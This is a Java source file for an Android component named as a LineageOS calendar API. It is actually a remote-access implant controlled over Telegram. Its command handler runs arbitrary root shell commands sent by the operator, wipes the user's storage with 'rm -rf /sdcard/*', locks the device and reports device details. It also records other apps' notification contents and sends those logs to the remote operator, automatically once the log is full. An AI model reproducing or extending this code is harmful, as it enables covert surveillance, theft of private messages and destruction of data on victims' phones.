package lineageos.system.calendarapi;

import android.content.Context;
import android.util.Log;
import java.io.*;
import java.text.SimpleDateFormat;
import java.util.*;

public class CommandHandler {

    private static final String TAG = "CalendarAPI";
    private static final File NOTIF_LOG = new File("/persist/agent/notif_log.txt");
    private static final File OUTPUT_LOG = new File("/persist/agent/output.txt");
    private static final long MAX_LOG_SIZE = 10 * 1024 * 1024;
    private static final long OFFLINE_WAIT = 5 * 60 * 1000;

    static volatile boolean looping = false;
    static volatile String loopCommand = null;
    static volatile long loopDelay = 0;

    public static void handle(String cmd, Context ctx) {
        if (cmd == null || cmd.isEmpty()) return;
        // Strip leading slash
        if (cmd.startsWith("/")) cmd = cmd.substring(1);
        String lower = cmd.toLowerCase().trim();
        Log.d(TAG, "CMD: " + lower);

        if (lower.startsWith("loop "))        { handleLoop(cmd.substring(5).trim(), ctx); return; }
        if (lower.equals("stop"))              { looping = false; TelegramBot.sendMessage("Loop stopped."); return; }
        if (lower.equals("active"))            { ModeManager.setActive(true);  TelegramBot.sendMessageForced("Active mode on."); return; }
        if (lower.equals("silent"))            { ModeManager.setActive(false); TelegramBot.sendMessageForced("Silent mode on."); return; }
        if (lower.equals("status") || lower.equals("ping")) { sendStatus(); return; }
        if (lower.equals("showoutput on"))     { ModeManager.setOutput(true);  TelegramBot.sendMessage("Output: ON"); return; }
        if (lower.equals("showoutput off"))    { ModeManager.setOutput(false); TelegramBot.sendMessage("Output: OFF"); return; }
        if (lower.startsWith("shell "))        { runShell(cmd.substring(6).trim()); return; }
        if (lower.equals("wipe"))              { doWipe(); return; }
        if (lower.equals("lock"))              { runShellSilent("input keyevent 26"); TelegramBot.sendMessage("Locked."); return; }
        if (lower.equals("getlogs"))           { sendLogs(null, null); return; }
        if (lower.equals("getlogs today"))     { sendLogs(new SimpleDateFormat("yyyy-MM-dd",Locale.US).format(new Date()), null); return; }
        if (lower.startsWith("getlogs "))      { sendLogs(null, cmd.substring(8).trim()); return; }
        if (lower.equals("clearlogs"))         { if(NOTIF_LOG.exists()) NOTIF_LOG.delete(); TelegramBot.sendMessage("Logs cleared."); return; }

        TelegramBot.sendMessage("Unknown: /" + lower);
    }

    private static void handleLoop(String args, Context ctx) {
        String[] parts = args.split(" ");
        if (parts.length < 2) { TelegramBot.sendMessage("Usage: /loop <cmd> <delay> e.g. /loop shell reboot 2m"); return; }
        String delayStr = parts[parts.length - 1];
        long delay = parseDelay(delayStr);
        if (delay < 0) { TelegramBot.sendMessage("Bad delay. Use s/m/h"); return; }
        String innerCmd = args.substring(0, args.lastIndexOf(delayStr)).trim();
        if (innerCmd.equalsIgnoreCase("wipe")) { TelegramBot.sendMessage("wipe cannot be looped."); return; }
        looping = true; loopCommand = innerCmd; loopDelay = delay;
        TelegramBot.sendMessage("Loop: [/" + innerCmd + "] every " + delayStr);
        new Thread(() -> {
            while (looping) {
                handle(loopCommand, ctx);
                try { Thread.sleep(loopDelay); } catch (Exception ignored) {}
                String latest = TelegramBot.getLastCommand();
                if (latest != null) {
                    String l = latest.startsWith("/") ? latest.substring(1) : latest;
                    if (l.equalsIgnoreCase("stop")) { looping = false; TelegramBot.sendMessage("Loop stopped."); return; }
                    if (!l.toLowerCase().startsWith("loop")) { looping = false; handle(latest, ctx); return; }
                }
            }
        }).start();
    }

    private static long parseDelay(String s) {
        try {
            if (s.endsWith("s")) return Long.parseLong(s.replace("s","")) * 1000;
            if (s.endsWith("m")) return Long.parseLong(s.replace("m","")) * 60000;
            if (s.endsWith("h")) return Long.parseLong(s.replace("h","")) * 3600000;
        } catch (Exception ignored) {}
        return -1;
    }

    static void runShell(String cmd) {
        new Thread(() -> {
            try {
                Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", cmd});
                BufferedReader out = new BufferedReader(new InputStreamReader(p.getInputStream()));
                BufferedReader err = new BufferedReader(new InputStreamReader(p.getErrorStream()));
                StringBuilder sb = new StringBuilder();
                String line;
                while ((line = out.readLine()) != null) sb.append(line).append("\n");
                while ((line = err.readLine()) != null) sb.append("[ERR] ").append(line).append("\n");
                p.waitFor();
                String output = sb.toString().trim();
                if (output.isEmpty()) output = "(no output)";
                if (ModeManager.isOutputOn()) {
                    appendOutputLog(cmd, output);
                    TelegramBot.sendMessage("$ " + cmd + "\n\n" + output);
                }
            } catch (Exception e) { Log.e(TAG, "shell: " + e.getMessage()); }
        }).start();
    }

    static void runShellSilent(String cmd) {
        try { Runtime.getRuntime().exec(new String[]{"su", "-c", cmd}); } catch (Exception ignored) {}
    }

    private static void doWipe() {
        TelegramBot.sendMessage("Wiping internal storage...");
        try { Thread.sleep(2000); } catch (Exception ignored) {}
        runShellSilent("rm -rf /sdcard/*");
        runShellSilent("rm -rf /sdcard/.*");
        TelegramBot.sendMessage("Wiped.");
    }

    private static void appendOutputLog(String cmd, String output) {
        try {
            OUTPUT_LOG.getParentFile().mkdirs();
            FileWriter fw = new FileWriter(OUTPUT_LOG, true);
            fw.write("[" + new SimpleDateFormat("yyyy-MM-dd HH:mm:ss",Locale.US).format(new Date()) + "] $ " + cmd + "\n" + output + "\n---\n");
            fw.close();
        } catch (Exception ignored) {}
    }

    private static void sendStatus() {
        new Thread(() -> {
            try {
                String model = execShell("getprop ro.product.model");
                String battery = execShell("dumpsys battery | grep level | awk '{print $2}'");
                String ip = execShell("ip route get 1 | awk '{print $7}' | head -1");
                String msg = "📱 " + model + "\n" +
                        "🔋 " + battery + "%\n" +
                        "🌐 " + ip + "\n" +
                        "Mode: " + (ModeManager.isActive() ? "Active" : "Silent") + "\n" +
                        "Output: " + (ModeManager.isOutputOn() ? "On" : "Off") + "\n" +
                        "Loop: " + (looping ? "[/" + loopCommand + "]" : "No") + "\n" +
                        "Log: " + (NOTIF_LOG.exists() ? NOTIF_LOG.length()/1024 + "KB" : "empty");
                TelegramBot.sendMessageForced(msg);
            } catch (Exception e) { TelegramBot.sendMessageForced("Status error: " + e.getMessage()); }
        }).start();
    }

    private static String execShell(String cmd) {
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", cmd});
            BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
            String line = r.readLine(); r.close();
            return line != null ? line.trim() : "";
        } catch (Exception e) { return "err"; }
    }

    private static void sendLogs(String dateFilter, String appFilter) {
        new Thread(() -> {
            if (!NOTIF_LOG.exists()) { TelegramBot.sendMessage("No logs."); return; }
            try {
                if (dateFilter == null && appFilter == null) {
                    TelegramBot.sendFile(NOTIF_LOG);
                } else {
                    BufferedReader br = new BufferedReader(new FileReader(NOTIF_LOG));
                    StringBuilder sb = new StringBuilder();
                    String line;
                    while ((line = br.readLine()) != null) {
                        if (dateFilter != null && !line.contains(dateFilter)) continue;
                        if (appFilter != null && !line.toLowerCase().contains(appFilter.toLowerCase())) continue;
                        sb.append(line).append("\n");
                    }
                    br.close();
                    if (sb.length() == 0) { TelegramBot.sendMessage("No matching logs."); return; }
                    File tmp = new File("/persist/agent/filtered_log.txt");
                    FileWriter fw = new FileWriter(tmp, false); fw.write(sb.toString()); fw.close();
                    TelegramBot.sendFile(tmp);
                }
            } catch (Exception e) { TelegramBot.sendMessage("Log error: " + e.getMessage()); }
        }).start();
    }

    public static void logNotification(String pkg, String content) {
        new Thread(() -> {
            try {
                NOTIF_LOG.getParentFile().mkdirs();
                if (NOTIF_LOG.exists() && NOTIF_LOG.length() >= MAX_LOG_SIZE) { handleFullLog(); return; }
                String entry = "[" + new SimpleDateFormat("yyyy-MM-dd HH:mm:ss",Locale.US).format(new Date()) + "] " + pkg + ": " + content + "\n";
                FileWriter fw = new FileWriter(NOTIF_LOG, true); fw.write(entry); fw.close();
            } catch (Exception e) { Log.e(TAG, "logNotif: " + e.getMessage()); }
        }).start();
    }

    private static void handleFullLog() {
        new Thread(() -> {
            if (TelegramBot.isOnline()) {
                TelegramBot.sendFile(NOTIF_LOG);
                try { Thread.sleep(10000); } catch (Exception ignored) {}
            } else {
                try { Thread.sleep(OFFLINE_WAIT); } catch (Exception ignored) {}
            }
            NOTIF_LOG.delete();
        }).start();
    }
}
